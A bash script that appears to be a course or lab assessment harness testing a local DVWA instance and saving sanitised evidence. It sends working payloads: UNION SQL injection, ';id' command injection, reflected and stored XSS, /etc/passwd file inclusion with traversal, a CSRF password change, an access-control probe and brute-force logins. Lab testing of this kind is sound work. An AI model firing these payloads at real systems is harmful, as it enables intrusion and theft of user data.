#!/usr/bin/env bash
# Task 04/05 test harness for the lab DVWA only.
#
#   ./test-dvwa.sh low           -> evidence/low/*         (Task 04, findings present)
#   ./test-dvwa.sh impossible    -> evidence/impossible/*  (Task 05 retest, findings resolved)
#
# It logs in (DVWA password typed at a prompt, never stored), sets the security level, and runs one
# check per area: authentication, access control, input handling, security headers. Each check saves
# the request and the response as evidence. Session IDs, CSRF tokens and password hashes are redacted
# or truncated. The CSRF check sets the password to its current value, so nothing actually changes.
# Refuses to run against anything but the in-scope lab target.
set -uo pipefail

U="http://192.168.122.1:4280"
LEVEL="${1:-low}"
case "$LEVEL" in low|medium|high|impossible) ;; *) echo "usage: $0 [low|medium|high|impossible]"; exit 1;; esac
HERE="$(cd "$(dirname "$0")" && pwd)"
OUT="$HERE/$LEVEL"; mkdir -p "$OUT"
JAR="$(mktemp)"; trap 'rm -f "$JAR"' EXIT

# sanitiser: redact session id and tokens, truncate any 32-char md5 hash to 8 chars
san() { sed -E "s/(PHPSESSID=)[0-9a-zA-Z]+/\1<redacted>/g; s/(user_token[^0-9a-f]{0,24})[0-9a-f]{32}/\1<redacted>/g; s/\b([0-9a-f]{8})[0-9a-f]{24}\b/\1... (hash truncated)/g"; }
tok() { curl -s -b "$JAR" -c "$JAR" "$1" | grep -oP "user_token' value='\K[0-9a-f]{32}" | head -1; }
# record: file, title, curl-args... ; writes a sanitised request+response block

read -rp 'DVWA username: ' DV_USER
read -rsp 'DVWA password: ' DV_PASS; echo

# --- log in and set the level ---
T="$(tok "$U/login.php")"
curl -s -b "$JAR" -c "$JAR" -o /dev/null -L --data-urlencode "username=$DV_USER" --data-urlencode "password=$DV_PASS" --data "Login=Login&user_token=$T" "$U/login.php"
if [ "$(curl -s -o /dev/null -w '%{http_code}' -b "$JAR" "$U/index.php")" != 200 ]; then echo "Login failed. Reset the DB at $U/setup.php and check the password."; exit 1; fi
T="$(tok "$U/security.php")"
curl -s -b "$JAR" -c "$JAR" -o /dev/null --data "security=$LEVEL&seclev_submit=Submit&user_token=$T" "$U/security.php"
echo "Logged in, security level set to $LEVEL. Running checks..."

# --- security headers (area: security headers) ---
{ echo "# Response headers and cookie flags on an authenticated page"; echo "# level=$LEVEL  $(date '+%Y-%m-%d %H:%M:%S %z')"; echo "\$ curl -sI $U/index.php"; echo;
  curl -s -I -b "$JAR" "$U/index.php"; } | san > "$OUT/headers.txt"

# --- input handling: SQL injection (area: input handling) ---
# the id form is GET on some builds and POST on others; try POST then fall back to GET
SQLI="id=1' UNION SELECT user, password FROM users#&Submit=Submit"
{ echo "# SQL injection: UNION query to read the users table"; echo "# level=$LEVEL  $(date '+%Y-%m-%d %H:%M:%S %z')";
  echo "\$ POST /vulnerabilities/sqli/  id=1' UNION SELECT user, password FROM users#"; echo;
  R="$(curl -s -b "$JAR" "$U/vulnerabilities/sqli/" --data-urlencode "id=1' UNION SELECT user, password FROM users#" --data "Submit=Submit")";
  echo "$R" | grep -ioE "(First name|Surname|admin|Welcome|error|SQL syntax)[^<]{0,60}" | head -20;
  echo; echo "# (GET variant, for builds where the form uses GET)";
  curl -s -b "$JAR" -G "$U/vulnerabilities/sqli/" --data-urlencode "id=1' UNION SELECT user, password FROM users#" --data "Submit=Submit" | grep -ioE "(Surname|admin)[^<]{0,50}" | head -10;
} | san > "$OUT/input-sqli.txt"

# --- input handling: command injection (area: input handling) ---
{ echo "# Command injection: append ;id to the ping input"; echo "# level=$LEVEL  $(date '+%Y-%m-%d %H:%M:%S %z')";
  echo "\$ POST /vulnerabilities/exec/  ip=127.0.0.1;id"; echo;
  curl -s -b "$JAR" "$U/vulnerabilities/exec/" --data-urlencode "ip=127.0.0.1;id" --data "Submit=Submit" | grep -ioE "(uid=[0-9].*|PING |bytes from|command|not found)[^<]{0,60}" | head -12;
} | san > "$OUT/input-cmdi.txt"

# --- input handling: reflected XSS (area: input handling) ---
{ echo "# Reflected XSS: does the name parameter come back unencoded?"; echo "# level=$LEVEL  $(date '+%Y-%m-%d %H:%M:%S %z')";
  echo "\$ GET /vulnerabilities/xss_r/?name=<script>alert(1)</script>"; echo;
  curl -s -b "$JAR" -G "$U/vulnerabilities/xss_r/" --data-urlencode "name=<script>alert(1)</script>" | grep -ioE "<script>alert\(1\)</script>|&lt;script&gt;|Hello [^<]{0,40}" | head -5;
  echo "# (a <script> line above = reflected unencoded; &lt;script&gt; = encoded/safe)";
} | san > "$OUT/input-xss-reflected.txt"

# --- input handling: stored XSS (area: input handling) ---
{ echo "# Stored XSS: submit a script in the guestbook, then reload the page"; echo "# level=$LEVEL  $(date '+%Y-%m-%d %H:%M:%S %z')";
  echo "\$ POST /vulnerabilities/xss_s/  txtName=edvyro-test  mtxMessage=<script>alert(1)</script>"; echo;
  curl -s -b "$JAR" "$U/vulnerabilities/xss_s/" --data-urlencode "txtName=edvyro-test" --data-urlencode "mtxMessage=<script>alert(1)</script>" --data "btnSign=Sign Guestbook" -o /dev/null;
  curl -s -b "$JAR" "$U/vulnerabilities/xss_s/" | grep -ioE "<script>alert\(1\)</script>|&lt;script&gt;|edvyro-test" | head -5;
  echo "# (a <script> line = stored unencoded; &lt;script&gt; = encoded/safe)";
} | san > "$OUT/input-xss-stored.txt"

# --- access control: file inclusion / LFI (area: access control + input) ---
{ echo "# File inclusion: can the page parameter read a file outside the app?"; echo "# level=$LEVEL  $(date '+%Y-%m-%d %H:%M:%S %z')";
  echo "\$ GET /vulnerabilities/fi/?page=/etc/passwd  (and a traversal variant)"; echo;
  curl -s -b "$JAR" -G "$U/vulnerabilities/fi/" --data-urlencode "page=/etc/passwd" | grep -E "root:.*:0:0:|daemon:|www-data:" | head -4;
  curl -s -b "$JAR" -G "$U/vulnerabilities/fi/" --data-urlencode "page=../../../../../../etc/passwd" | grep -E "root:.*:0:0:" | head -1;
  echo "# (root:x:0:0 lines = the file was included; nothing = blocked)";
} | san > "$OUT/ac-fi.txt"

# --- access control: CSRF (area: access control) ---
# change the password to its CURRENT value, so nothing actually changes; we only test whether it is accepted
{ echo "# CSRF: change the password via a plain GET (set to the same value, so nothing changes)"; echo "# level=$LEVEL  $(date '+%Y-%m-%d %H:%M:%S %z')";
  echo "\$ GET /vulnerabilities/csrf/?password_new=***&password_conf=***&Change=Change"; echo;
  curl -s -b "$JAR" -G "$U/vulnerabilities/csrf/" --data-urlencode "password_new=$DV_PASS" --data-urlencode "password_conf=$DV_PASS" --data "Change=Change" | grep -ioE "(Password Changed|passwords did not match|CSRF token is incorrect|missing)[^<]{0,40}" | head -3;
  echo "# (\"Password Changed\" with no token required = CSRF works)";
} | san > "$OUT/ac-csrf.txt"

# --- access control: broken access control (area: access control) ---
{ echo "# Broken access control: request another user_id on the bac module"; echo "# level=$LEVEL  $(date '+%Y-%m-%d %H:%M:%S %z')";
  echo "\$ GET /vulnerabilities/bac/?user_id=2&action=view"; echo;
  curl -s -b "$JAR" -G "$U/vulnerabilities/bac/" --data-urlencode "user_id=2" --data-urlencode "action=view" | grep -ioE "(First name|Surname|User ID|not authori|forbidden|admin)[^<]{0,50}" | head -12;
} | san > "$OUT/ac-bac.txt"

# --- authentication: no brute-force protection (area: authentication) ---
unset DV_PASS
{ echo "# Authentication: five wrong logins in a row on the brute-force module"; echo "# level=$LEVEL  $(date '+%Y-%m-%d %H:%M:%S %z')";
  echo "\$ GET /vulnerabilities/brute/?username=admin&password=wrong{1..5}&Login=Login"; echo;
  for i in 1 2 3 4 5; do
    code_and_msg="$(curl -s -b "$JAR" -G "$U/vulnerabilities/brute/" --data-urlencode "username=admin" --data-urlencode "password=wrong$i" --data "Login=Login" | grep -ioE "(incorrect|Welcome to the password protected area|locked|too many)[^<]{0,40}" | head -1)";
    echo "attempt $i: ${code_and_msg:-<no lockout message>}";
  done;
  echo "# (same 'incorrect' every time, no lockout or delay = brute force is not limited)";
} | san > "$OUT/auth-bruteforce.txt"

curl -s -o /dev/null -b "$JAR" "$U/logout.php"
echo "Done. Evidence written to $OUT/"
ls -1 "$OUT/"
